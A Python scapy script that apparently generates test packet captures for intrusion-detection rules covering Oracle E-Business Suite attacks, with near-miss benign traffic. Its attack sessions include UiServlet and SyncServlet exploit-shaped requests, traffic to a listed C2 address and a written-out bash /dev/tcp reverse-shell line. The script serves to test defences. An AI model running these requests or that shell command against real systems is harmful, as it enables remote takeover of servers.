#!/usr/bin/env python3
import os
import random
from scapy.all import IP, TCP, Raw, wrpcap

OUT = os.path.join(os.path.dirname(__file__), "..", "testdata")

# Lab addresses
EBS = "10.0.0.10"
USER = "10.0.0.50"
ATTACKER = "200.107.207.26"
OTHER = "198.51.100.23"
PREVIEW = "/OA_HTML/OA.jsp?page=/oracle/apps/xdo/oa/template/webui/TemplatePreviewPG"


# Build a TCP session with a single request and response, including handshake and teardown
def tcp_session(src, dst, dport, client_payload,
                server_payload=b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n"):
    sport = random.randint(30000, 60000)
    cs, ss = random.randint(1, 2**31), random.randint(1, 2**31)
    p = []
    p.append(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="S", seq=cs))
    p.append(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="SA", seq=ss, ack=cs + 1))
    p.append(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="A", seq=cs + 1, ack=ss + 1))
    p.append(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="PA", seq=cs + 1, ack=ss + 1) / Raw(client_payload))
    cs2 = cs + 1 + len(client_payload)
    p.append(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="A", seq=ss + 1, ack=cs2))
    if server_payload:
        p.append(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="PA", seq=ss + 1, ack=cs2) / Raw(server_payload))
    ss2 = ss + 1 + len(server_payload or b"")
    p.append(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="FA", seq=cs2, ack=ss2))
    p.append(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="FA", seq=ss2, ack=cs2 + 1))
    p.append(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="A", seq=cs2 + 1, ack=ss2 + 1))
    return p


# Build a raw HTTP request
def http(method, path, host="ebs.lab.local", body=b"", ctype="application/x-www-form-urlencoded"):
    hdr = f"{method} {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: lab-test\r\n"
    if body:
        hdr += f"Content-Type: {ctype}\r\nContent-Length: {len(body)}\r\n"
    return hdr.encode() + b"\r\n" + body


# Build traffic for each documented attack behavior
def attack_sessions():
    s = []
    # Chain A UiServlet request (1000001, 1000002)
    body = (b"redirectFromJsp=1&getUiType=<?xml version=\"1.0\"?><initialize>"
            b"<param name=\"return_url\">http://203.0.113.9:8000/placeholder</param>"
            b"</initialize>")
    s += tcp_session(ATTACKER, EBS, 8000, http("POST", "/OA_HTML/configurator/UiServlet", body=body))
    # Chain B SyncServlet POST (1000003)
    s += tcp_session(OTHER, EBS, 8000, http("POST", "/OA_HTML/SyncServlet", body=b"placeholder=1"))
    # Template preview with TMP and DEF codes (1000004)
    s += tcp_session(OTHER, EBS, 8000, http("GET", PREVIEW + "&TemplateCode=TMP4142434445&TemplateType=XSL-TEXT"))
    s += tcp_session(OTHER, EBS, 8000, http("GET", PREVIEW + "&TemplateCode=DEF0102030405&TemplateType=XSL-TEXT"))
    # Outbound connection to a published C2 IP (1000005)
    s += tcp_session(EBS, "162.55.17.215", 443, b"\x16\x03\x01\x00\x05hello", server_payload=b"")
    # Inert reverse-shell text in an outbound stream (1000007)
    s += tcp_session(EBS, "203.0.113.77", 4444, b"sh -c bash -i >& /dev/tcp/203.0.113.77/4444 0>&1\n", server_payload=b"")
    return s


# Build normal traffic, including near-misses that look like the attack
def benign_sessions():
    s = []
    normal = [
        "/OA_HTML/AppsLogin",
        "/OA_HTML/RF.jsp?function_id=1234",
        "/OA_HTML/OA.jsp?page=/oracle/apps/fnd/framework/navigate/webui/HomePG",
        # Near-miss: legitimate template code (should not hit 1000004)
        PREVIEW + "&TemplateCode=XXAP_INVOICE&TemplateType=RTF",
        # Near-miss: plain GET to UiServlet (should not hit 1000001/1000002)
        "/OA_HTML/configurator/UiServlet",
        "/OA_MEDIA/logo.png",
    ]
    for _ in range(5):
        for path in normal:
            s += tcp_session(USER, EBS, 8000, http("GET", path))
    # Near-miss: internal UiServlet POST (should not hit 1000001/1000002)
    s += tcp_session(USER, EBS, 8000, http("POST", "/OA_HTML/configurator/UiServlet",
                                           body=b"configId=4471&action=save"))
    s += tcp_session(USER, EBS, 8000, http("POST", "/OA_HTML/OA.jsp", body=b"_rp=1&evtSrc=Submit"))
    # Near-miss: normal outbound HTTPS to an allow-listed server (should not hit 1000005/1000008)
    s += tcp_session(EBS, "93.184.216.34", 443, b"\x16\x03\x01\x00\x05hello", server_payload=b"")
    # Near-miss: EBS server connecting to its internal database (should not hit 1000008)
    s += tcp_session(EBS, "10.0.0.20", 1521, b"\x00\x3a\x00\x00\x01\x00\x00\x00", server_payload=b"")
    return s


# Write both PCAPs to testdata/
if __name__ == "__main__":
    random.seed(5150)
    os.makedirs(OUT, exist_ok=True)
    wrpcap(os.path.join(OUT, "attack.pcap"), attack_sessions())
    wrpcap(os.path.join(OUT, "benign.pcap"), benign_sessions())
    print("wrote testdata/attack.pcap and testdata/benign.pcap")
